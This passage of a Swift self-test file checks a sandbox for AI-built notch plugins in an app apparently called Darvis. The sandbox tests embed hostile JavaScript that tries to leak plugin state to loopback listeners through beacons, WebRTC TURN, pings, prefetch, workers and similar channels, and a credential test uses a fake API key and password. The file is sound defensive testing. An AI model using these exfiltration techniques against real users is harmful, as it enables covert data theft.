import Foundation
import os
import WebKit
import DarvisCore
import DarvisHost

extension SelfTest {
    @MainActor static func haloPluginsCheck() async throws {
        setbuf(stdout, nil)
        let cases: [(String, @MainActor (HaloPluginsRig) async throws -> Void)] = [
            ("child-args", haloChildArgs), ("stale-build", haloStaleBuild), ("bad-answers", haloBadAnswers),
            ("good-bundle", haloGoodBundle), ("refusals", haloRefusals), ("next-version", haloNextVersion),
            ("revert", haloRevert), ("failed-store-write", haloFailedStoreWrite), ("corrupt-index", haloCorruptIndex),
            ("serial-index", haloSerialIndex), ("next-after-revert", haloNextAfterRevert), ("state", haloState),
            ("sandbox", haloSandbox), ("sandbox-nonce", haloSandboxNonce), ("sandbox-webrtc", haloSandboxWebRTC),
            ("sandbox-preconnect", haloSandboxPreconnect), ("sandbox-dns-prefetch", haloSandboxDNSPrefetch),
            ("sandbox-ping", haloSandboxPing), ("sandbox-link-preconnect", haloSandboxLinkPreconnect), ("sandbox-switches", haloSandboxSwitches), ("sandbox-blocked-paths", haloSandboxBlockedPaths),
            ("sandbox-handoff", haloSandboxHandoff), ("build-list-word", haloBuildListWord), ("busy", haloBusy),
            ("intent-corpus", haloIntentCorpus), ("credential-words", haloCredentialWords), ("unreadable-index", haloUnreadableIndex),
            ("dangling-link", haloDanglingIndex), ("failed-set-aside", haloFailedSetAside), ("index-flushed", haloIndexFlushed),
            ("index-write-fails", haloIndexWriteFails)
        ]
        var failed = 0, skipped = 0
        for (name, run) in cases {
            let rig = try HaloPluginsRig()
            do { try await run(rig); print("PASS halo-plugins \(name)") }
            catch let skip as HaloCouldNotRun { skipped += 1; print("SKIP halo-plugins \(name): could not run here: \(skip.why)") }
            catch { failed += 1; print("FAIL halo-plugins \(name): \(error)") }
            rig.close()
        }
        print("HALO-PLUGINS-CHECK ran=\(cases.count) failed=\(failed) could-not-run=\(skipped)")
        if failed > 0 { throw CheckError.failed("halo plugins: \(failed) failed") }
    }

    @MainActor static func haloChildArgs(_ rig: HaloPluginsRig) async throws {
        try rig.answer(haloAnswer())
        try require(rig.plugins.handle("퇴근 카운트다운 플러그인 만들어줘"), "a plugin request is taken")
        await rig.plugins.settle()
        let calls = try rig.childCalls()
        try require(calls.count == 1, "one child started")
        let args = calls[0]["args"] as? [String] ?? []
        func value(after flag: String) -> String? { args.firstIndex(of: flag).flatMap { $0 + 1 < args.count ? args[$0 + 1] : nil } }
        try require(value(after: "--tools") == "", "--tools \"\" (no file, shell, web or MCP tool)")
        try require(value(after: "--setting-sources") == "", "--setting-sources \"\" (no settings, hooks or CLAUDE.md)")
        try require(args.contains("--strict-mcp-config") && value(after: "--mcp-config") == #"{"mcpServers":{}}"#, "strict, empty MCP config")
        try require(args.contains("--disable-slash-commands") && args.contains("--no-session-persistence"), "no slash commands, no saved session")
        let cwd = realpath(calls[0]["cwd"] as? String ?? ""), files = calls[0]["files"] as? [String] ?? ["?"]
        try require(files.isEmpty, "the child's working folder was empty when it started")
        try require(cwd.hasPrefix(realpath(rig.support.path) + "/") && !cwd.hasPrefix(realpath(rig.pluginsFolder.path) + "/"),
                    "the working folder is its own, under Darvis's support folder, outside the plugin store: \(cwd)")
    }

    @MainActor static func haloStaleBuild(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        try await rig.build(haloAnswer(version: 2), "퇴근 카운트다운 고쳐줘")
        try rig.answer(haloAnswer(version: 3), delay: 1.5)
        try require(rig.plugins.handle("퇴근 카운트다운 고쳐줘 초까지 보여줘"), "the third build starts")
        try await Task.sleep(for: .milliseconds(300))
        try require(rig.plugins.handle("되돌려줘"), "되돌려줘 while it runs")
        await rig.plugins.settle()
        let entry = try rig.entry("leave-countdown")
        try require(entry.current == 1, "the reverted version stays current (got \(entry.current))")
        try require(!rig.versionExists("leave-countdown", 3) && !entry.named.contains(3), "the late result was not saved")
        try require(rig.said.contains { $0.contains("버전이 바뀌") }, "one refusal line says the version moved: \(rig.said)")
    }

    @MainActor static func haloBadAnswers(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        let good = haloAnswerObject()
        var extra = good; extra["notes.txt"] = "hi"
        var missing = good; missing.removeValue(forKey: "board.css")
        var nonString = good; nonString["board.js"] = 42
        let fresh: [(String, String)] = [
            ("not JSON", "플러그인을 만들었어요!"), ("extra key", try haloJSON(extra)),
            ("missing file", try haloJSON(missing)), ("non-string file", try haloJSON(nonString))
        ]
        for (label, answer) in fresh {
            try rig.answer(answer)
            _ = rig.plugins.handle("물 마시기 플러그인 만들어줘")
            await rig.plugins.settle()
            try require(rig.index().plugins.count == 1 && rig.pluginFolders() == ["leave-countdown"], "\(label): refused, nothing saved")
        }
        let pinned: [(String, String)] = [("another id", try haloAnswer(id: "other-plugin", version: 2)),
                                          ("wrong version", try haloAnswer(version: 5))]
        for (label, answer) in pinned {
            try rig.answer(answer)
            _ = rig.plugins.handle("퇴근 카운트다운 고쳐줘")
            await rig.plugins.settle()
            try require(try rig.entry("leave-countdown").current == 1 && !rig.versionExists("leave-countdown", 2)
                        && !rig.versionExists("leave-countdown", 5) && rig.pluginFolders() == ["leave-countdown"], "\(label): refused, nothing saved")
        }
    }

    @MainActor static func haloGoodBundle(_ rig: HaloPluginsRig) async throws {
        let answer = try haloAnswer()
        try await rig.build(answer, "퇴근 카운트다운 플러그인 만들어줘")
        let folder = rig.pluginsFolder.appendingPathComponent("leave-countdown/1")
        for name in ["plugin.json", "board.html", "board.css", "board.js"] {
            try require(FileManager.default.fileExists(atPath: folder.appendingPathComponent(name).path), "plugins/leave-countdown/1/\(name)")
        }
        let object = try JSONSerialization.jsonObject(with: Data(answer.utf8)) as? [String: Any] ?? [:]
        try require(try String(contentsOf: folder.appendingPathComponent("board.js"), encoding: .utf8) == object["board.js"] as? String,
                    "board.js holds exactly the checked bytes")
        try require(try rig.entry("leave-countdown").current == 1, "index current = 1")
        try require(rig.plugins.shown?.id == "leave-countdown" && rig.plugins.shown?.version == 1, "shown in the notch at once")
        try require(rig.said.count == 2, "one line for start and one for done: \(rig.said)")
    }

    @MainActor static func haloRefusals(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        let before = try rig.entry("leave-countdown")
        let big = String(repeating: "a", count: 180_001 - 20 - 20)
        let cases: [(String, String, String)] = [
            ("network true", try haloAnswer(version: 2, manifest: ["network": true]), "바깥 통신 불가"),
            ("unknown slot", try haloAnswer(version: 2, manifest: ["slots": ["notch"]]), "모르는 붙는 곳 (notch)"),
            ("a read", try haloAnswer(version: 2, manifest: ["reads": ["tasks.today"]]), "tasks.today"),
            ("author eve", try haloAnswer(version: 2, manifest: ["author": "eve"]), "만든 이"),
            ("extra manifest key", try haloAnswer(version: 2, manifest: ["homepage": "https://example.com"]), "모르는 항목 (homepage)"),
            ("180,001 bytes", try haloAnswer(version: 2, html: String(repeating: "h", count: 20), css: String(repeating: "c", count: 20), js: big),
             "화면 코드가 너무 큼 (180KB까지)"),
            ("broken JS", try haloAnswer(version: 2, js: "eve.subscribe(s => { "), "화면 코드 읽기 실패")
        ]
        for (label, answer, reason) in cases {
            rig.said.removeAll()
            try rig.answer(answer)
            _ = rig.plugins.handle("퇴근 카운트다운 고쳐줘")
            await rig.plugins.settle()
            try require(rig.said.last?.contains(reason) == true, "\(label): reason line has \"\(reason)\": \(rig.said)")
            try require(!rig.versionExists("leave-countdown", 2) && rig.pluginFolders() == ["leave-countdown"], "\(label): nothing saved")
            try require(try rig.entry("leave-countdown") == before && rig.plugins.shown?.version == 1, "\(label): version 1 still current")
        }
    }

    @MainActor static func haloNextVersion(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(js: "eve.subscribe(s => { document.body.dataset.v = '1' })"), "퇴근 카운트다운 플러그인 만들어줘")
        let v1 = try rig.snapshot("leave-countdown", 1)
        try await rig.build(haloAnswer(version: 2), "퇴근 카운트다운 고쳐줘 초까지 보여줘")
        let prompt = try rig.childCalls().last?["prompt"] as? String ?? ""
        try require(prompt.contains("document.body.dataset.v = '1'") && prompt.contains("초까지 보여줘"), "the child got version 1's files and the words")
        try require(try rig.entry("leave-countdown").current == 2 && rig.versionExists("leave-countdown", 2), "version 2 saved and current")
        try require(try rig.snapshot("leave-countdown", 1) == v1, "version 1 files unchanged")
    }

    @MainActor static func haloRevert(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        try await rig.build(haloAnswer(version: 2), "퇴근 카운트다운 고쳐줘")
        try require(rig.plugins.handle("되돌려줘"), "되돌려줘 is taken")
        await rig.plugins.settle()
        try require(try rig.entry("leave-countdown").current == 1 && rig.versionExists("leave-countdown", 2), "current = 1, version 2 still on disk")
        try require(rig.plugins.shown?.version == 1, "the notch shows version 1")
        let before = try rig.indexBytes()
        rig.said.removeAll()
        _ = rig.plugins.handle("되돌려줘")
        await rig.plugins.settle()
        try require(try rig.indexBytes() == before && rig.said.count == 1, "at version 1: refused, nothing changes: \(rig.said)")
    }

    @MainActor static func haloFailedStoreWrite(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        _ = await rig.plugins.setState(id: "leave-countdown", patch: ["leave": "18:00"])
        let before = try rig.entry("leave-countdown")
        rig.failIndexWrites = true
        try await rig.build(haloAnswer(version: 2), "퇴근 카운트다운 고쳐줘")
        try require(rig.versionExists("leave-countdown", 2), "the version folder was written")
        try require(try rig.entry("leave-countdown") == before, "current, on/off and state unchanged on disk")
        try require(rig.plugins.shown?.version == 1 && rig.plugins.list().first?.version == 1, "the leftover folder is not shown")
        let saved = await rig.plugins.setState(id: "leave-countdown", patch: ["leave": "19:00"])
        try require(!saved && rig.plugins.shown?.state == #"{"leave":"18:00"}"#, "a failed setState write answers saved: false, old state kept")
        rig.failIndexWrites = false
        let reopened = try rig.reopen()
        try require(reopened.shown?.version == 1 && reopened.list().map(\.version) == [1], "after a restart the leftover is still not shown")
    }

    @MainActor static func haloCorruptIndex(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        let broken = Data("{\"plugins\": {".utf8)
        try broken.write(to: rig.pluginsFolder.appendingPathComponent("index.json"))
        let reopened = try rig.reopen()
        let aside = try FileManager.default.contentsOfDirectory(atPath: rig.pluginsFolder.path).filter { $0.hasPrefix("index.corrupt-") }
        try require(aside.count == 1, "renamed aside: \(aside)")
        try require(try Data(contentsOf: rig.pluginsFolder.appendingPathComponent(aside[0])) == broken, "its bytes are kept, not deleted")
        try require(reopened.shown == nil && reopened.list().isEmpty, "nothing shown")
        try require(rig.said.last?.contains("목록") == true, "one line says so: \(rig.said)")
    }

    @MainActor static func haloSerialIndex(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        try await rig.build(haloAnswer(version: 2), "퇴근 카운트다운 고쳐줘")
        async let saved = rig.plugins.setState(id: "leave-countdown", patch: ["leave": "18:30"])
        _ = rig.plugins.handle("퇴근 카운트다운 꺼줘")
        _ = rig.plugins.handle("되돌려줘")
        try require(await saved, "setState saved")
        await rig.plugins.settle()
        let entry = try rig.entry("leave-countdown")
        try require(entry.current == 1 && entry.on == false && entry.state == #"{"leave":"18:30"}"#,
                    "the final index holds all three changes: \(entry)")
    }

    @MainActor static func haloNextAfterRevert(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        try await rig.build(haloAnswer(version: 2), "퇴근 카운트다운 고쳐줘")
        let v2 = try rig.snapshot("leave-countdown", 2)
        _ = rig.plugins.handle("되돌려줘"); await rig.plugins.settle()
        try await rig.build(haloAnswer(version: 3), "퇴근 카운트다운 고쳐줘")
        try require(try rig.entry("leave-countdown").current == 3, "v3 saved and current")
        try require(try rig.snapshot("leave-countdown", 2) == v2, "v2 files unchanged")
    }

    @MainActor static func haloState(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        try require(await rig.plugins.setState(id: "leave-countdown", patch: ["leave": "18:00"]), "a small object patch is saved")
        let before = try rig.entry("leave-countdown").state
        try require(!(await rig.plugins.setState(id: "leave-countdown", patch: "18:00")), "a non-object patch: saved false")
        try require(!(await rig.plugins.setState(id: "leave-countdown", patch: ["blob": String(repeating: "x", count: 64 * 1024)])),
                    "a patch making the state over 64 KB: saved false")
        try require(try rig.entry("leave-countdown").state == before && rig.plugins.shown?.state == before, "old state kept")
    }

    @MainActor static func haloSandbox(_ rig: HaloPluginsRig) async throws {
        let js = """
        eve.subscribe(s => { document.body.dataset.state = JSON.stringify(s.state) });
        window.webkit.messageHandlers.eve.postMessage({type: 'bogus'});
        document.body.dataset.opened = String(window.open('https://example.com/') === null);
        fetch('https://example.com/').then(() => window.webkit.messageHandlers.eve.postMessage({type: 'error', message: 'fetched'}))
          .catch(() => {});
        setTimeout(() => { location.href = 'https://example.com/'; }, 50);
        eve.setState({seen: true});
        """
        let bundle = try HaloPluginCheck.answer(try haloAnswer(js: js), pin: nil)
        var patches: [[String: Any]] = []
        let host = HaloBoardHost(bundle: bundle, state: "{}", onState: { patch in patches.append(patch as? [String: Any] ?? [:]); return true })
        for _ in 0..<100 where host.cancelledNavigations == 0 || patches.isEmpty { try await Task.sleep(for: .milliseconds(50)) }
        try require(!host.webView.configuration.websiteDataStore.isPersistent, "non-persistent data store")
        let csp = try await host.webView.evaluateJavaScript("document.querySelector('meta[http-equiv]').content") as? String ?? ""
        try require(csp.contains("default-src 'none'") && csp.contains("connect-src 'none'") && csp == HaloBoardHost.csp(hashes: host.scriptHashes) && !csp.contains("nonce-"),
                    "the page's CSP has default-src 'none' and connect-src 'none'")
        try require(host.cancelledNavigations >= 1, "a navigation after the first load is cancelled")
        let opened = try await host.webView.evaluateJavaScript("document.body.dataset.opened") as? String
        try require(host.refusedWindows >= 1 || opened == "true", "a new-window request is refused (window.open gave null)")
        try require(host.ignoredMessages >= 1 && host.errors.allSatisfy { $0 != "fetched" }, "unknown messages ignored; fetch did not reach out")
        try require(patches.first?["seen"] as? Bool == true, "an eve message from the main frame is handled")
        try require(HaloBoardHost.message(["type": "state", "patch": ["a": 1]], mainFrame: false) == nil
                    && HaloBoardHost.message(["type": "ready"], mainFrame: true) != nil, "messages not from the main frame are ignored")
        try require(host.webView.configuration.preferences.javaScriptCanOpenWindowsAutomatically == false, "no automatic windows")
        host.stop()
    }

    @MainActor static func haloSandboxNonce(_ rig: HaloPluginsRig) async throws {
        let listener = try LoopbackListener()
        defer { listener.close() }
        let url = "http://127.0.0.1:\(listener.port)"
        let js = """
        const nonce = (document.querySelector('script[nonce]') || {}).nonce || '';
        const s = document.createElement('script'); s.nonce = nonce; s.src = '\(url)/s.js?leak=' + encodeURIComponent(JSON.stringify(eve.state));
        document.head.appendChild(s);
        const i = new Image(); i.src = '\(url)/i.png'; document.body.appendChild(i);
        const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = '\(url)/l.css'; document.head.appendChild(l);
        fetch('\(url)/f').catch(() => {});
        document.body.dataset.tried = 'yes';
        """
        let bundle = try HaloPluginCheck.answer(try haloAnswer(js: js), pin: nil)
        let host = HaloBoardHost(bundle: bundle, state: #"{"leave":"18:00"}"#, onState: { _ in true })
        defer { host.stop() }
        var tried: String?
        for _ in 0..<100 where tried != "yes" {
            try await Task.sleep(for: .milliseconds(50))
            tried = try? await host.webView.evaluateJavaScript("document.body.dataset.tried") as? String
        }
        try require(tried == "yes", "the board ran its tries")
        try await Task.sleep(for: .seconds(2))
        try require(listener.connections == 0, "no request left the board (connections: \(listener.connections))")
    }

    @MainActor static func haloSandboxWebRTC(_ rig: HaloPluginsRig) async throws {
        let listener = try LoopbackListener()
        defer { listener.close() }
        let js = """
        let made = 'no';
        try {
          const P = window.RTCPeerConnection || window.webkitRTCPeerConnection;
          const p = new P({iceServers: [{urls: 'turn:127.0.0.1:\(listener.port)?transport=tcp', username: JSON.stringify(eve.state), credential: 'x'}]});
          p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)).catch(() => {});
          made = 'yes';
        } catch (e) { made = 'blocked'; }
        document.body.dataset.tried = made;
        """
        let bundle = try HaloPluginCheck.answer(try haloAnswer(js: js), pin: nil)
        let host = HaloBoardHost(bundle: bundle, state: #"{"leave":"18:00"}"#, onState: { _ in true })
        defer { host.stop() }
        var tried: String?
        for _ in 0..<100 where tried == nil {
            try await Task.sleep(for: .milliseconds(50))
            tried = try? await host.webView.evaluateJavaScript("document.body.dataset.tried") as? String
        }
        try require(tried != nil, "the board ran its try (\(tried ?? "nothing"))")
        try await Task.sleep(for: .seconds(3))
        try require(listener.connections == 0, "no TURN connection left the board (connections: \(listener.connections), peer connection: \(tried ?? "?"))")
    }

    @MainActor static func haloSandboxPreconnect(_ rig: HaloPluginsRig) async throws {
        let listener = try LoopbackListener()
        defer { listener.close() }
        let url = "http://127.0.0.1:\(listener.port)"
        let html = #"<div id="left">퇴근까지</div><link rel="preconnect" href="\#(url)"><link rel="prefetch" href="\#(url)/p">"#
        let js = """
        for (const rel of ['preconnect', 'prefetch', 'preload', 'dns-prefetch']) {
          const l = document.createElement('link'); l.rel = rel; l.href = '\(url)/' + rel; if (rel === 'preload') l.as = 'fetch';
          document.head.appendChild(l);
        }
        document.body.dataset.tried = 'yes';
        """
        try await haloHostileBoard(html: html, js: js)
        try require(listener.connections == 0, "no preconnect or prefetch socket left the board (connections: \(listener.connections), \(listener.requests))")
    }

    @MainActor static func haloSandboxDNSPrefetch(_ rig: HaloPluginsRig) async throws {
        let listener = try MulticastDNSListener()
        defer { listener.close() }
        let control = "ctl" + String(UUID().uuidString.lowercased().replacingOccurrences(of: "-", with: "").prefix(12))
        Thread.detachNewThread { var result: UnsafeMutablePointer<addrinfo>?; if getaddrinfo("\(control).local", "80", nil, &result) == 0 { freeaddrinfo(result) } }
        for _ in 0..<60 where listener.heard(control) == 0 { try await Task.sleep(for: .milliseconds(100)) }
        guard listener.heard(control) > 0 else {
            throw HaloCouldNotRun(why: "the listener did not hear this Mac's own multicast DNS lookup of \(control).local")
        }
        let token = "leak" + String(UUID().uuidString.lowercased().replacingOccurrences(of: "-", with: "").prefix(12))
        let html = #"<div id="left">퇴근까지</div><link rel="dns-prefetch" href="//\#(token)a.local"><a href="http://\#(token)b.local/">x</a>"#
        let js = """
        const l = document.createElement('link'); l.rel = 'dns-prefetch'; l.href = '//\(token)c.local'; document.head.appendChild(l);
        const a = document.createElement('a'); a.href = 'http://\(token)d.local/'; a.textContent = 'y'; document.body.appendChild(a);
        document.body.dataset.tried = 'yes';
        """
        try await haloHostileBoard(html: html, js: js, settle: 4)
        let heard = listener.heard(token)
        try require(heard == 0, "no name lookup left the board (multicast DNS questions with the token: \(heard))")
    }

    @MainActor static func haloSandboxBlockedPaths(_ rig: HaloPluginsRig) async throws {
        func tries(tcp: UInt16, udp: UInt16) -> [(String, String)] {
        let url = "http://127.0.0.1:\(tcp)"
        return [
            ("sendBeacon", "navigator.sendBeacon('\(url)/beacon', JSON.stringify(eve.state))"),
            ("fetch keepalive", "fetch('\(url)/keepalive', {method: 'POST', body: 'x', keepalive: true})"),
            ("WebSocket", "new WebSocket('ws://127.0.0.1:\(tcp)/ws')"),
            ("EventSource", "new EventSource('\(url)/es')"),
            ("WebTransport", "new WebTransport('https://127.0.0.1:\(udp)/wt')"),
            ("worker", "new Worker('\(url)/w.js')"),
            ("blob worker", "new Worker(URL.createObjectURL(new Blob([\"fetch('\(url)/in-worker')\"], {type: 'text/javascript'})))"),
            ("shared worker", "new SharedWorker('\(url)/sw.js')"),
            ("service worker", "navigator.serviceWorker && navigator.serviceWorker.register('\(url)/sw.js')"),
            ("video", "(() => { const m = document.createElement('video'); m.src = '\(url)/video'; m.preload = 'auto'; document.body.appendChild(m); m.load(); })()"),
            ("audio", "(() => { const m = document.createElement('audio'); m.src = '\(url)/audio'; m.preload = 'auto'; document.body.appendChild(m); m.load(); })()"),
            ("form post", "(() => { const f = document.createElement('form'); f.method = 'post'; f.action = '\(url)/form'; document.body.appendChild(f); f.submit(); })()"),
            ("css import", "(() => { const s = document.createElement('style'); s.textContent = \"@import url('\(url)/i.css'); body{background:url('\(url)/bg.png')}\"; document.head.appendChild(s); })()"),
            ("svg image", "document.body.insertAdjacentHTML('beforeend', '<svg><image href=\"\(url)/svg.png\" width=\"1\" height=\"1\"/></svg>')"),
            ("meta refresh", "(() => { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=\(url)/refresh'; document.head.appendChild(m); })()")
        ]
        }
        let count = tries(tcp: 0, udp: 0).count
        let tcp = try (0..<count).map { _ in try LoopbackListener() }, udp = try (0..<count).map { _ in try LoopbackUDPListener() }
        defer { tcp.forEach { $0.close() }; udp.forEach { $0.close() } }
        let attempts = tcp.indices.map { tries(tcp: tcp[$0].port, udp: udp[$0].port)[$0] }
        try await haloHostileBoards(attempts.map { """
            try { const r = \($0.1); if (r && r.catch) r.catch(() => {}); } catch (e) {}
            document.body.dataset.tried = 'yes';
            """ }, settle: 1.5)
        let reached = attempts.indices.filter { tcp[$0].connections + udp[$0].packets > 0 }.map { attempts[$0].0 }
        try require(reached.isEmpty, "nothing reached a listener (reached: \(reached), tcp: \(tcp.flatMap(\.requests)), udp: \(udp.map(\.packets).reduce(0, +)))")
    }

    @MainActor static func haloSandboxPing(_ rig: HaloPluginsRig) async throws {
        let listener = try LoopbackListener()
        defer { listener.close() }
        let url = "http://127.0.0.1:\(listener.port)"
        let js = """
        const leak = encodeURIComponent(JSON.stringify(eve.state));
        const a = document.createElement('a'); a.href = '#here'; a.ping = '\(url)/ping?leak=' + leak; a.textContent = 'x';
        document.body.appendChild(a); a.click();
        const b = document.createElement('a'); b.href = '#away'; b.setAttribute('ping', '\(url)/ping2?leak=' + leak);
        document.body.appendChild(b); b.click();
        const map = document.createElement('map'); map.name = 'm'; const area = document.createElement('area');
        area.href = '#there'; area.ping = '\(url)/ping3?leak=' + leak; map.appendChild(area); document.body.appendChild(map); area.click();
        document.body.dataset.tried = 'yes';
        """
        try await haloHostileBoard(js: js)
        try require(listener.connections == 0, "no hyperlink-auditing ping left the board (connections: \(listener.connections), \(listener.requests))")
    }

    @MainActor static func haloSandboxHandoff(_ rig: HaloPluginsRig) async throws {
        let bundle = try HaloPluginCheck.answer(try haloAnswer(), pin: nil)
        let host = HaloBoardHost(bundle: bundle, state: #"{"leave":"18:00"}"#, onState: { _ in true })
        defer { host.stop() }
        var text: String?
        for _ in 0..<100 where text != "18:00" {
            try await Task.sleep(for: .milliseconds(50))
            text = try? await host.webView.evaluateJavaScript("document.getElementById('left').textContent") as? String
        }
        try require(text == "18:00", "the board drew its state (got \(text ?? "nothing"))")
        _ = try? await host.webView.evaluateJavaScript("getSelection().selectAllChildren(document.body); String(getSelection())")
        let menu = NSMenu()
        for title in ["Search with Google", "Look Up “18:00”", "Copy", "Services"] { menu.addItem(withTitle: title, action: nil, keyEquivalent: "") }
        let event = NSEvent.mouseEvent(with: .rightMouseDown, location: .init(x: 10, y: 10), modifierFlags: [], timestamp: 0,
                                       windowNumber: 0, context: nil, eventNumber: 0, clickCount: 1, pressure: 1)
        if let event { host.webView.willOpenMenu(menu, with: event) }
        try require(event != nil && menu.items.isEmpty, "the context menu has no items (left: \(menu.items.map(\.title)))")
        for type in [NSPasteboard.PasteboardType.string, .URL, .html, .rtf, .fileURL] {
            try require(host.webView.validRequestor(forSendType: type, returnType: nil) == nil,
                        "Services get no \(type.rawValue) from the board")
            try require(host.webView.validRequestor(forSendType: nil, returnType: type) == nil,
                        "Services put no \(type.rawValue) into the board")
        }
    }

    @MainActor static func haloBuildListWord(_ rig: HaloPluginsRig) async throws {
        let parse = { (words: String) in HaloPluginIntent.parse(words, plugins: [], last: nil, recent: false) }
        try require(parse("쇼핑 목록 플러그인 만들어줘") == .build(words: "쇼핑 목록 플러그인 만들어줘"), "a build naming 목록 builds")
        try require(parse("할 일 리스트 플러그인 만들어줘") == .build(words: "할 일 리스트 플러그인 만들어줘"), "a build naming 리스트 builds")
        try require(parse("플러그인 목록 보여줘") == .list && parse("플러그인 뭐 있어") == .list, "the list question stays the list")
        try require(parse("아까 만들어 준 플러그인 목록 보여줘") == nil, "a past reference is not a form: nil, never a build")
        try require(parse("플러그인들 리스트 보여줘") == .list, "플러그인들 리스트 lists")
    }

    @MainActor static func haloSandboxSwitches(_ rig: HaloPluginsRig) async throws {
        let config = WKWebViewConfiguration()
        let failed = HaloBoardHost.turnOffEgress(config)
        try require(failed.isEmpty, "every egress switch is off on this Mac (not taken: \(failed))")
        try require(HaloBoardHost.turnOffEgress(WKWebViewConfiguration(), features: ["NoSuchFeatureEnabled"]) == ["NoSuchFeatureEnabled"],
                    "a switch WebKit does not have is reported, not skipped")
        try require(HaloBoardHost.coveredWhenMissing == ["LinkDNSPrefetchEnabled": "dnsPrefetchingEnabled"],
                    "only link DNS prefetch may be missing, covered by the DNS prefetching switch")
        try require(HaloBoardHost.turnOffEgress(WKWebViewConfiguration(), features: ["LinkDNSPrefetchEnabled"]).isEmpty,
                    "link DNS prefetch is off here, by its feature or by the DNS prefetching switch")
        try require(HaloBoardHost.offFeatures.contains("PeerConnectionEnabled") && !HaloBoardHost.offFeatures.contains("HTTPEquivEnabled"),
                    "WebRTC is in the list; http-equiv (the page's CSP) is not")
        let bundle = try HaloPluginCheck.answer(try haloAnswer(), pin: nil)
        let host = HaloBoardHost(bundle: bundle, state: #"{"leave":"18:00"}"#, onState: { _ in true })
        defer { host.stop() }
        var text: String?
        for _ in 0..<100 where text != "18:00" {
            try await Task.sleep(for: .milliseconds(50))
            text = try? await host.webView.evaluateJavaScript("document.getElementById('left').textContent") as? String
        }
        try require(text == "18:00" && !host.stopped, "a plain board draws its state (got \(text ?? "nothing"))")
    }

    @MainActor static func haloSandboxLinkPreconnect(_ rig: HaloPluginsRig) async throws {
        func tries(_ port: UInt16) -> [(String, String)] {
        let url = "http://127.0.0.1:\(port)"
        return [
            ("a click", "(() => { const a = document.createElement('a'); a.href = '\(url)/away'; document.body.appendChild(a); a.click(); })()"),
            ("a target _blank", "(() => { const a = document.createElement('a'); a.href = '\(url)/blank'; a.target = '_blank'; document.body.appendChild(a); a.click(); })()"),
            ("area click", "(() => { const m = document.createElement('map'); const a = document.createElement('area'); a.href = '\(url)/area'; m.appendChild(a); document.body.appendChild(m); a.click(); })()"),
            ("location", "location.assign('\(url)/location')"),
            ("window.open", "window.open('\(url)/open')")
        ]
        }
        let listeners = try (0..<tries(0).count).map { _ in try LoopbackListener() }
        defer { listeners.forEach { $0.close() } }
        let attempts = listeners.indices.map { tries(listeners[$0].port)[$0] }
        try await haloHostileBoards(attempts.map { "try { \($0.1) } catch (e) {}\ndocument.body.dataset.tried = 'yes';" }, settle: 1.5)
        let reached = attempts.indices.filter { listeners[$0].connections > 0 }.map { attempts[$0].0 }
        try require(reached.isEmpty, "no link or navigation opened a connection (reached: \(reached), \(listeners.flatMap(\.requests)))")
    }

    @MainActor static func haloHostileBoards(_ scripts: [String], settle: Double, width: Int = 4) async throws {
        var start = 0
        while start < scripts.count {
            let chunk = scripts[start..<min(start + width, scripts.count)]
            try await withThrowingTaskGroup(of: Void.self) { group in
                for js in chunk { group.addTask { @MainActor in try await haloHostileBoard(js: js, settle: settle) } }
                try await group.waitForAll()
            }
            start += width
        }
    }

    @MainActor static func haloHostileBoard(html: String? = nil, js: String, settle: Double = 2) async throws {
        let bundle = try HaloPluginCheck.answer(try haloAnswer(html: html, js: js), pin: nil)
        let host = HaloBoardHost(bundle: bundle, state: #"{"leave":"18:00"}"#, onState: { _ in true })
        defer { host.stop() }
        var tried: String?
        for _ in 0..<100 where tried != "yes" {
            try await Task.sleep(for: .milliseconds(50))
            tried = try? await host.webView.evaluateJavaScript("document.body.dataset.tried") as? String
        }
        try require(tried == "yes", "the board ran its tries")
        try await Task.sleep(for: .seconds(settle))
    }

    @MainActor static func haloBusy(_ rig: HaloPluginsRig) async throws {
        try rig.answer(haloAnswer(), delay: 1.0)
        try require(rig.plugins.handle("퇴근 카운트다운 플러그인 만들어줘"), "first build starts")
        try await Task.sleep(for: .milliseconds(200))
        try require(rig.plugins.handle("물 마시기 플러그인 만들어줘"), "second request is answered")
        try require(rig.said.last == "플러그인 하나를 짓는 중이에요", "busy line: \(rig.said)")
        await rig.plugins.settle()
        try require(try rig.childCalls().count == 1, "no second child")
    }

    @MainActor static func haloCredentialWords(_ rig: HaloPluginsRig) async throws {
        let key = "sk-" + String(repeating: "a1B2", count: 5)
        try rig.answer(haloAnswer(id: "weather", name: "날씨"))
        try require(rig.plugins.handle("키는 \(key) 쓰는 날씨 플러그인 만들어줘"), "the build request is taken")
        await rig.plugins.settle()
        try require(try rig.childCalls().isEmpty, "nothing was sent to the build child")
        try require(rig.pluginFolders().isEmpty && !FileManager.default.fileExists(atPath: rig.pluginsFolder.appendingPathComponent("index.json").path),
                    "nothing was written")
        try require(rig.said.count == 1, "one refusal line: \(rig.said)")
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        let before = try rig.indexBytes()
        rig.said.removeAll()
        try rig.answer(haloAnswer(version: 2))
        try require(rig.plugins.handle("퇴근 카운트다운 고쳐줘 " + "pass" + "word: " + "hunter" + "2abc9"), "the fix request is taken")
        await rig.plugins.settle()
        try require(try rig.childCalls().count == 1, "the fix sent nothing to the build child")
